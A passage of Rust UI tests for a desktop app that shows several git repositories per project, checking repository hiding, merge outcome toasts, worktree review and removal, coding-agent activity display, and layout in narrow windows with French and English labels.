    h.state_mut().dispatch(vec![Event::AddRepo { project: "p-shop".into(), path: "/home/me/site".into() }]);
    steps(&mut h, 3);
    let (own, site) = (repo_key("/home/me/shop"), repo_key("/home/me/site"));
    h.state_mut().dispatch(vec![worktree_changes(&own, "/home/me/shop", "main", "front.rs"), worktree_changes(&site, "/home/me/site", "main", "index.html")]);
    steps(&mut h, 3);
    for file in ["Fichier modifié front.rs dans shop", "Fichier modifié index.html dans site"] {
        assert!(h.query_by_label(file).is_some(), "{file}");
    }
}

#[test]
fn the_outcome_of_a_merge_is_told_even_if_a_repository_was_added_meanwhile() {
    for ended_first in [false, true] {
        let dir = temp_dir(&format!("add-repo-merge-{ended_first}"));
        let mut h = harness(&dir);
        merge_review(&mut h, review_summary(protocol::ReviewState::Ahead));
        assert!(click_merge(&mut h, "Fusionner…"));
        confirm_merge(&mut h, "Fusionner");
        let failed = protocol::MergeOutcome::Failed { problem: protocol::Problem::GitFailed { detail: "disk full".into() } };
        let add = Event::AddRepo { project: "p-shop".into(), path: "/home/me/site".into() };
        let before = h.state().pending_toasts();
        // Added while it runs, or once it ended and before its outcome was closed.
        if ended_first {
            answer_merge(&mut h, failed);
            h.state_mut().dispatch(vec![add]);
        } else {
            h.state_mut().dispatch(vec![add]);
            steps(&mut h, 3);
            answer_merge(&mut h, failed);
        }
        steps(&mut h, 3);
        assert_eq!(h.state().pending_toasts(), before + 1, "{ended_first}");
        assert!(h.query_all_by_label_contains("disk full").next().is_some(), "{ended_first}");
    }
}

#[test]
fn a_folder_that_went_is_said_and_the_picker_fits_the_smallest_window() {
    let dir = temp_dir("add-repo-gone");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let gone = |key: &str, path: &str| {
        let Event::Agent(AgentEvent::Changes(set)) = shop_repos(&[]) else { unreachable!() };
        let error = Some(protocol::Problem::DirNotFound { path: path.into() });
        Event::Agent(AgentEvent::Changes(protocol::ChangeSet { key: key.into(), root: None, error, ..set }))
    };
    h.state_mut().dispatch(vec![Event::AddRepo { project: "p-shop".into(), path: "/home/me/site".into() }]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![gone(&repo_key("/home/me/site"), "/home/me/site")]);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Dépôt site : ").is_some());
    assert!(h.query_by_label_contains("Dépôt site, ").is_none(), "never all committed");

    // The project's own folder: the dialog says why nothing can go there.
    h.state_mut().dispatch(vec![Event::SetProjectCwd("p-shop".into(), Some("/home/me/away".into()))]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![gone("p-shop", "/home/me/away")]);
    steps(&mut h, 3);
    h.get_by_label(&project_menu("shop")).click();
    steps(&mut h, 3);
    h.get_by_label("Ajouter un dépôt…").click();
    steps(&mut h, 5);
    assert!(h.query_by_label("En attente de l'agent…").is_none());
    assert!(h.query_all_by_label_contains("/home/me/away").next().is_some());

    h.set_size(Vec2::new(640.0, 400.0));
    steps(&mut h, 3);
    h.get_by_label("Déjà ici…").click();
    steps(&mut h, 5);
    let add = h.get_by_label("Ajouter ce dépôt").rect();
    assert!(add.max.y <= 400.0, "{add:?}");
}

#[test]
fn the_strip_tells_what_one_agent_does_in_each_repository() {
    use protocol::{ActivityKind, ActivityTarget};
    let dir = temp_dir("several-repos-strip");
    let mut h = harness(&dir);
    let card = shop_of_repos(&mut h);
    let session = h.state().world.card(&card).unwrap().session();
    assert!(watches(&h).is_empty());
    activity_hello(&mut h, true);
    steps(&mut h, 3);
    assert_eq!(watches(&h), [true], "asked for without the view");
    let room = h.state().room();
    assert!(h.query_by_label_contains("Au travail dans").is_none());

    let mut info =
        SessionInfo { session: session.clone(), status: TermStatus::Running, background: true, ..h.state().world.card(&card).unwrap().info.clone().unwrap_or_else(|| told_session(&session)) };
    info.command = Some("claude".into());
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
    let now = unix_ms();
    let start = |id: &str| protocol::ActivityEvent { subagent: Some(id.into()), subagent_type: Some("general-purpose".into()), ..journal_event(now, ActivityKind::SubagentStart) };
    let named = |id: &str, task: &str| protocol::ActivityEvent {
        tool: Some("Agent".into()),
        delegated_to: Some(id.into()),
        target: Some(ActivityTarget::Text { text: task.into() }),
        ..journal_event(now, ActivityKind::Tool)
    };
    let login = format!("{SHOP_WEB}/.claude/worktrees/login");
    let events = vec![
        protocol::ActivityEvent { cwd: Some("/home/me/shop".into()), ..journal_event(now, ActivityKind::Prompt) },
        start("s1"),
        named("s1", "Archive route"),
        start("s2"),
        named("s2", "Archive button"),
        subagent_read(now, "s1", "general-purpose", "shop-api/src/clients.rs"),
        subagent_read(now, "s2", "general-purpose", &format!("{login}/src/page.svelte")),
    ];
    send_activity(&mut h, &session, events);
    assert!(h.query_by_label("Au travail dans shop-api : Archive route · Read clients.rs").is_some());
    let web = "Au travail dans shop-web : Archive button · Read page.svelte";
    assert!(h.query_by_label_contains("Dépôt shop-web").is_some_and(|n| label_of(&n).contains("un agent y travaille")));
    assert_eq!(h.state().room(), room, "the terminals keep their size");
    // A click shows the changes where it works: in that worktree.
    h.get_by_label(web).click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.viewed_worktrees.get(&repo_key(SHOP_WEB)), Some(&login));

    // The view takes the activity over, and gives it back; another project does not ask for it.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert_eq!(watches(&h), [true, true, false, true]);
    let blog = add_project(&mut h, "blog", Rect::from_min_size(pos2(2000.0, 0.0), Vec2::new(500.0, 300.0)));
    h.state_mut().dispatch(vec![Event::EnterSpace(blog)]);
    steps(&mut h, 3);
    assert_eq!(watches(&h), [true, true, false, true, false]);
}

#[test]
fn a_hidden_repository_is_forgotten_and_stays_hidden_after_a_restart() {
    let dir = temp_dir("several-repos-hidden");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    h.state_mut().dispatch(vec![Event::ShowRepo { project: "p-shop".into(), path: SHOP_WEB.into(), shown: false }]);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("shop-web").is_none());
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::Unwatch { key: repo_key(SHOP_WEB) }));
    h.state_mut().save_now();
    drop(h);
    let mut h = harness(&dir);
    steps(&mut h, 3);
    assert_eq!(h.state().world.projects[0].hidden_repos, [SHOP_WEB]);
    h.state_mut().dispatch(vec![shop_repos(&[SHOP_API, SHOP_WEB])]);
    steps(&mut h, 3);
    assert_eq!(h.state().world.repos("p-shop"), [repo_key(SHOP_API)]);
}

#[test]
fn many_repositories_fit_in_a_narrow_window_in_english() {
    let dir = temp_dir("several-repos-narrow");
    let mut h = harness_in(&dir, Lang::En);
    shop_of_repos(&mut h);
    let paths: Vec<String> = (0..12).map(|i| format!("/home/me/shop/service-{i:02}")).collect();
    h.state_mut().dispatch(vec![shop_repos(&paths.iter().map(String::as_str).collect::<Vec<_>>()), Event::ShowChanges]);
    for width in [1440.0, 1000.0, 640.0] {
        h.set_size(Vec2::new(width, 700.0));
        steps(&mut h, 4);
        assert!(h.query_by_label_contains(" repositories").is_some(), "{width}: the way to the others");
        for node in h.query_all_by_label_contains("Repository service-") {
            assert!(node.rect().max.x <= width, "{width}: {:?}", node.rect());
        }
    }
    assert!(h.query_by_label("No agent at work in these repositories").is_some() || h.state().world.repo_work.is_empty());
}

/// A session the agent has only just told.
fn told_session(session: &str) -> SessionInfo {
    SessionInfo {
        session: session.into(),
        status: TermStatus::Running,
        command: None,
        cwd: None,
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: None,
        agent_transcript: None,
        last_prompt: None,
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    }
}

#[test]
fn long_and_unusual_names_stay_in_a_narrow_window() {
    let long = format!("/home/me/shop/{}", "a-very-long-repository-name-".repeat(8));
    let paths = ["/home/me/shop/dépôt à part", SHOP_API, &long];
    for (lang, clean, menu, whole, repos) in
        [(Lang::Fr, "tout est commité", "Commandes du projet shop", "Tout le dossier", "Dépôts"), (Lang::En, "all committed", "Commands of project shop", "The whole folder", "Repositories")]
    {
        let dir = temp_dir(&format!("several-repos-names-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        shop_of_repos(&mut h);
        h.state_mut().dispatch(vec![shop_repos(&paths), Event::ShowChanges]);
        steps(&mut h, 3);
        for path in paths {
            let branch = format!("feature/{}", "long-branch-".repeat(10));
            let set = worktree_changes(&repo_key(path), path, &branch, &format!("{}/file.rs", "deep".repeat(30)));
            h.state_mut().dispatch(vec![set, repo_worktrees(path)]);
        }
        h.state_mut().dispatch(vec![folder_changes(&repo_key(SHOP_API), SHOP_API, "main")]);
        for width in [1440.0, 1000.0, 640.0] {
            h.set_size(Vec2::new(width, 700.0));
            steps(&mut h, 4);
            assert!(h.query_all_by_label_contains(clean).next().is_some(), "{lang:?} {width}");
            inside(&h, width, "header and panel");
            h.get_by_label(menu).click();
            steps(&mut h, 4);
            assert!(h.query_by_label(whole).is_some(), "{lang:?} {width}");
            inside(&h, width, "terminal menu");
            h.key_press(Key::Escape);
            steps(&mut h, 4);
            h.get_by_label(&project_menu("shop")).click();
            steps(&mut h, 4);
            h.get_by_label_contains(repos).click();
            steps(&mut h, 6);
            inside(&h, width, "project menu");
            h.key_press(Key::Escape);
            h.key_press(Key::Escape);
            steps(&mut h, 4);
        }
    }
}

/// Every named widget is within the window's width.
fn inside(h: &Harness<'_, App>, width: f32, what: &str) {
    for n in h.query_all_by(|n| n.label().is_some_and(|l| !l.is_empty())) {
        let r = n.rect();
        assert!(r.min.x >= -0.5 && r.max.x <= width + 0.5, "{what}, {width}: {:?} at {r:?}", label_of(&n));
    }
}

#[test]
fn a_layout_without_hidden_repositories_shows_them_all() {
    let dir = temp_dir("several-repos-older");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    h.state_mut().dispatch(vec![Event::ShowRepo { project: "p-shop".into(), path: SHOP_WEB.into(), shown: false }]);
    steps(&mut h, 3);
    h.state_mut().save_now();
    drop(h);
    // As a version before them wrote it.
    let file = dir.join("layout.json");
    let mut layout: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(&file).unwrap()).unwrap();
    assert!(layout["projects"][0].as_object_mut().unwrap().remove("hidden_repos").is_some());
    std::fs::write(&file, layout.to_string()).unwrap();
    let mut h = harness(&dir);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![shop_repos(&[SHOP_API, SHOP_WEB])]);
    steps(&mut h, 3);
    assert_eq!(h.state().world.repos("p-shop"), [repo_key(SHOP_API), repo_key(SHOP_WEB)]);
}

/// The figure of the "Changes" tab's button, as the status bar says it.
fn changes_tab(h: &Harness<'_, App>) -> usize {
    h.state().changes.tab_label(&h.state().world).count
}

#[test]
fn hiding_every_repository_leaves_the_folder_alone_until_one_is_shown_again() {
    let dir = temp_dir("several-repos-none");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let show = |h: &mut Harness<'_, App>, path: &str, shown: bool| {
        h.state_mut().dispatch(vec![Event::ShowRepo { project: "p-shop".into(), path: path.into(), shown }]);
        steps(h, 3);
    };
    assert_eq!(h.state().world.change_counts["p-shop"], 2);
    show(&mut h, SHOP_WEB, false);
    assert_eq!(h.state().world.change_counts["p-shop"], 1);
    show(&mut h, SHOP_API, false);
    assert_eq!(h.state().world.change_counts["p-shop"], 0, "nothing of the hidden ones is counted");
    h.state_mut().dispatch(vec![Event::ShowChanges]);
    steps(&mut h, 3);
    assert_eq!(changes_tab(&h), 0);
    assert!(h.query_by_label_contains("shop-api").is_none() && h.query_by_label_contains("Aucun agent au travail").is_none());
    // The project's menu still lists them: the way back.
    let row = widget_rect(&h, &project_row("shop")).center();
    right_click_at(&mut h, row);
    h.get_by(|n| n.role() == egui::accesskit::Role::Button && n.label().is_some_and(|l| l.starts_with("Dépôts"))).click();
    steps(&mut h, 5);
    h.get_by_label("shop-api").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.repos("p-shop"), [repo_key(SHOP_API)]);
    let watched = protocol::AgentCmd::Watch { key: repo_key(SHOP_API), path: SHOP_API.into() };
    assert_eq!(h.state().agent_sent().iter().filter(|c| **c == watched).count(), 2, "watched again");
}

#[test]
fn a_repository_that_goes_while_it_is_reviewed_gives_the_panel_back() {
    let dir = temp_dir("several-repos-gone");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let login = format!("{SHOP_WEB}/.claude/worktrees/login");
    h.state_mut().dispatch(vec![Event::ReviewWorktree { project: repo_key(SHOP_WEB), path: login.clone() }]);
    steps(&mut h, 3);
    assert!(h.state().changes.reviewing(&repo_key(SHOP_WEB)));
    h.state_mut().dispatch(vec![shop_repos(&[SHOP_API])]);
    steps(&mut h, 3);
    assert!(!h.state().changes.reviewing(&repo_key(SHOP_WEB)) && h.state().world.reviewed_worktrees.is_empty());
    assert_eq!(h.state().changes.panel_key(&h.state().world), Some(repo_key(SHOP_API)));
    // Its answers come late: nothing comes back.
    answer_review(&mut h, &repo_key(SHOP_WEB), Some(protocol::ReviewSummary { worktree: login, ..review_summary(protocol::ReviewState::Ahead) }), None);
    h.state_mut().dispatch(vec![repo_worktrees(SHOP_WEB)]);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("shop-web").is_none() && h.state().worktrees.list(&repo_key(SHOP_WEB)).is_none());
    // What is left is listed together, as before: a new one is followed there.
    let docs = "/home/me/shop/shop-docs";
    h.state_mut().dispatch(vec![shop_repos(&[SHOP_API, docs])]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![changed_now(docs, "guide.md")]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Fichier modifié guide.md dans shop-docs").is_some(), "every repository is listed");
    assert_eq!(h.state().changes.panel_key(&h.state().world), Some(repo_key(docs)), "and the last one modified is followed");
}

/// A file modified just now in a repository.
fn changed_now(path: &str, file: &str) -> Event {
    let AgentEvent::Changes(set) = changes(&repo_key(path), &[(file, tcanvas::shell::world::unix_now())]) else { unreachable!() };
    Event::Agent(AgentEvent::Changes(protocol::ChangeSet { root: Some(path.into()), branch: Some("main".into()), ..set }))
}

#[test]
fn a_worktree_that_goes_in_one_repository_leaves_the_other_ones_review_on_screen() {
    let dir = temp_dir("several-repos-other");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let login = |path: &str| format!("{path}/.claude/worktrees/login");
    h.state_mut().dispatch(vec![Event::ViewWorktree(repo_key(SHOP_API), Some(login(SHOP_API)))]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::ReviewWorktree { project: repo_key(SHOP_WEB), path: login(SHOP_WEB) }]);
    steps(&mut h, 3);
    // An agent removes the worktree of the first one, which was shown before.
    let Event::Agent(AgentEvent::Worktrees(mut list)) = repo_worktrees(SHOP_API) else { unreachable!() };
    list.worktrees.truncate(1);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list))]);
    steps(&mut h, 3);
    assert!(h.state().world.viewed_worktrees.is_empty());
    assert!(h.state().changes.reviewing(&repo_key(SHOP_WEB)));
    assert_eq!(h.state().world.shown_repos.get("p-shop"), Some(&repo_key(SHOP_WEB)), "the review being read stays");
}

/// Every named widget is within the window's width.
#[test]
fn the_repositories_buttons_of_the_changes_tab_keep_their_names_on_one_line() {
    let dir = temp_dir("several-repos-buttons");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let names = ["shop-admin", "shop-api", "shop-mobile", "shop-web"];
    let paths = names.map(|n| format!("/home/me/shop/{n}"));
    h.state_mut().dispatch(vec![shop_repos(&paths.each_ref().map(String::as_str)), Event::ShowChanges]);
    steps(&mut h, 4);
    h.state_mut().dispatch(paths.iter().map(|path| worktree_changes(&repo_key(path), path, "main", "a.rs")).collect());
    steps(&mut h, 4);
    let all = widget_rect(&h, "Tous");
    for name in names {
        let button = widget_rect(&h, name);
        assert!((button.height() - all.height()).abs() < 1.0, "{name}: {button:?}, next to {all:?}");
    }
}

/// The agent of `card`, opened on the whole folder, works in `path` through a subagent.
fn work_in(h: &mut Harness<'_, App>, card: &str, path: &str) {
    let session = h.state().world.card(card).unwrap().session();
    activity_hello(h, true);
    // The app asks for the activity before the agent tells any.
    steps(h, 2);
    let info = SessionInfo { command: Some("claude".into()), cwd: Some("/home/me/shop".into()), background: true, agent_session_id: Some("4f1c".into()), ..told_session(&session) };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
    let now = unix_ms();
    let prompt = protocol::ActivityEvent { cwd: Some("/home/me/shop".into()), ..journal_event(now, protocol::ActivityKind::Prompt) };
    send_activity(h, &session, vec![prompt, subagent_read(now, "s1", "general-purpose", &format!("{path}/src/page.svelte"))]);
}

#[test]
fn a_merge_waits_for_the_agent_of_the_whole_folder_that_works_in_the_base() {
    let dir = temp_dir("several-repos-merge-busy");
    let mut h = harness(&dir);
    let card = shop_of_repos(&mut h);
    let login = format!("{SHOP_WEB}/.claude/worktrees/login");
    h.state_mut().dispatch(vec![Event::ReviewWorktree { project: repo_key(SHOP_WEB), path: login.clone() }]);
    steps(&mut h, 3);
    answer_review(&mut h, &repo_key(SHOP_WEB), Some(protocol::ReviewSummary { worktree: login, branch: Some("feat/login".into()), ..review_summary(protocol::ReviewState::Ahead) }), None);
    work_in(&mut h, &card, SHOP_API);
    assert!(click_merge(&mut h, "Fusionner…"), "at work next to it: it can be merged");
    steps(&mut h, 30);
    h.get_by_label("Annuler").click();
    steps(&mut h, 30);
    work_in(&mut h, &card, SHOP_WEB);
    assert!(!click_merge(&mut h, "Fusionner…"), "a coding agent changes the files the merge would move");
}

#[test]
fn a_worktree_where_a_subagent_works_is_not_offered_for_removal() {
    let dir = temp_dir("several-repos-clean-busy");
    let mut h = harness(&dir);
    let card = shop_of_repos(&mut h);
    let login = format!("{SHOP_WEB}/.claude/worktrees/login");
    let Event::Agent(AgentEvent::Worktrees(mut list)) = repo_worktrees(SHOP_WEB) else { unreachable!() };
    list.worktrees[1] = protocol::Worktree { dirty: Some(false), merged: Some(true), branch_deletable: true, ahead: Some(0), ..list.worktrees[1].clone() };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list))]);
    steps(&mut h, 3);
    work_in(&mut h, &card, &login);
    h.state_mut().dispatch(vec![Event::RemoveWorktree { project: repo_key(SHOP_WEB), path: login, delete_branch: true }]);
    steps(&mut h, 3);
    assert!(h.state().worktrees.cleanup_open() && !h.state().worktrees.has_dialog(), "kept while an agent works in it");
}

#[test]
fn a_repository_held_by_the_agent_is_followed_once_the_user_says_so() {
    let dir = temp_dir("several-repos-held");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let held = |paths: &[&str]| {
        let Event::Agent(AgentEvent::Changes(set)) = shop_repos(&[SHOP_API, SHOP_WEB]) else { unreachable!() };
        Event::Agent(AgentEvent::Changes(protocol::ChangeSet { repos_held: paths.iter().map(|p| p.to_string()).collect(), watched: Some("/home/me/shop".into()), place: None, ..set }))
    };
    h.state_mut().dispatch(vec![held(&[SHOP_WEB]), Event::ShowChanges]);
    steps(&mut h, 3);
    assert_eq!(h.state().world.repos("p-shop"), [repo_key(SHOP_API)]);
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::Unwatch { key: repo_key(SHOP_WEB) }), "git is not run in it");
    assert!(h.query_by_label_contains("1 non suivi").is_some());

    // The menu stays open while several are ticked.
    h.get_by_label(&project_menu("shop")).click();
    steps(&mut h, 3);
    h.get_by(|n| n.role() == egui::accesskit::Role::Button && n.label().is_some_and(|l| l.starts_with("Dépôts"))).click();
    steps(&mut h, 5);
    for name in ["shop-web", "shop-api"] {
        let boxes: Vec<_> = h.query_all_by_role_and_label(egui::accesskit::Role::CheckBox, name).collect();
        assert_eq!(boxes.len(), 1, "{name}");
        boxes[0].click();
        drop(boxes);
        steps(&mut h, 3);
    }
    let shop = &h.state().world.projects[0];
    assert_eq!((shop.trusted_repos.as_slice(), shop.hidden_repos.as_slice()), (&[SHOP_WEB.to_string()][..], &[SHOP_API.to_string()][..]));
    assert_eq!(h.state().world.repos("p-shop"), [repo_key(SHOP_WEB)]);

    // A late answer about the folder the project had before changes nothing.
    h.state_mut().dispatch(vec![Event::SetProjectCwd("p-shop".into(), Some("/home/me/other".into())), held(&[])]);
    steps(&mut h, 3);
    assert!(h.state().world.found_repos.is_empty());
}

#[test]
fn the_outcome_of_a_merge_is_told_even_if_its_repository_was_hidden_meanwhile() {
    let dir = temp_dir("several-repos-merge-hidden");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let login = format!("{SHOP_WEB}/.claude/worktrees/login");
    h.state_mut().dispatch(vec![Event::ReviewWorktree { project: repo_key(SHOP_WEB), path: login.clone() }]);
    steps(&mut h, 3);
    answer_review(&mut h, &repo_key(SHOP_WEB), Some(protocol::ReviewSummary { worktree: login, branch: Some("feat/login".into()), ..review_summary(protocol::ReviewState::Ahead) }), None);
    assert!(click_merge(&mut h, "Fusionner…"));
    confirm_merge(&mut h, "Fusionner");
    let [protocol::AgentCmd::Merge { id, key, .. }] = &merges_sent(&h)[..] else { panic!("one merge") };
    assert_eq!(*key, repo_key(SHOP_WEB), "in the repository reviewed");
    let id = *id;
    h.state_mut().dispatch(vec![Event::ShowRepo { project: "p-shop".into(), path: SHOP_WEB.into(), shown: false }]);
    steps(&mut h, 3);
    let before = h.state().pending_toasts();
    let problem = protocol::Problem::GitFailed { detail: "disk full".into() };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Merged { id, key: repo_key(SHOP_WEB), outcome: protocol::MergeOutcome::Failed { problem } })]);
    steps(&mut h, 3);
    assert_eq!(h.state().pending_toasts(), before + 1);
    assert!(h.query_by_label_contains("disk full").is_some());
}
